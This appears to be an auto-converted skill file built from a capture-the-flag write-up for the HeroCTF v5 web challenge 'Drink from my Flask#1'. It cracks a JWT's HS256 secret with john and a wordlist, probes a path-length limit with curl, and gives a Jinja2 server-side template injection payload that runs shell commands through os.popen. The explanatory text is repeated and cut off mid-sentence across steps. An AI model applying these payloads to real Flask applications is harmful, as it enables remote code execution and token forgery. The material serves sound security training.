---
id: challenge-drink-from-my-flask-1-b8ddeb
name: Drink from my Flask#1
description: 87 solves / 168 points Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [drink from my flask 1, xss, heroctf v 5, drink, flask]
tools: [burpsuite, curl, python, john]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-6833cbc648af
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Drink from my Flask#1

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-6833cbc648af.json` (`TECH-521045E067FECB25`)
**Source validation:** `imported`

## When to use

- Drink from my Flask#1
- xss
- HeroCTF V 5

## Steps

### 1. Enumeration

Home page: In here, we need to supply op, n1, n2 GET parameters, otherwise it'll return "Invalid operation". Burp Suite HTTP history: When we go to /, it'll set a new cookie called token, and it's a JWT (JSON Web Token). Note: It's highlighted in green is because of the "JSON Web Tokens" extension in Burp Suite. JWT Decoded: As you can see, it's using algorithm HS256, which is HMAC + SHA256. In the payload section, it has a role claim, it's currently set to guest. Hmm... Since HS256 is a symmetr

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|19:06:17(HKT)] └> john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256 [...] key (?) [...]

### 2. Exploitation

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|21:20:45(HKT)]
└> curl http://dyn-04.heroctf.fr:12369/$(python3 -c "print('A' * 34)")
/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA was not foundOnly routes / and /adminPage are available                                                                                                       ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Web/Drink-from-my-Flask#1)-[2023.05.13|21:20:47(HKT)]
└> curl http://dyn-04.heroctf.fr:12369/$(python3 -c "print('A' * 35)")
Anormaly long payload
```

### 3. Exploitation (command 2)

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w

```python
config.update(key=value)
```

### 4. Exploitation (command 3)

According to HackTricks, we could gain RCE via the following payload: Ahh... I now know why the "Anormaly long payload" exist... As you can see, the path is limited to 34 characters. So... We need to craft a SSTI payload that less than 35 characters. To bypass that, we can use the config object instance in Flask. This object instance stores the server's configuration: In that object instance, it has a method called update, which add/update an attribute in that object instance: That being said, w Documented artifact: \{\{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('ls -lah').read() \}\}

## Placeholders to review

`HKT`, `AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
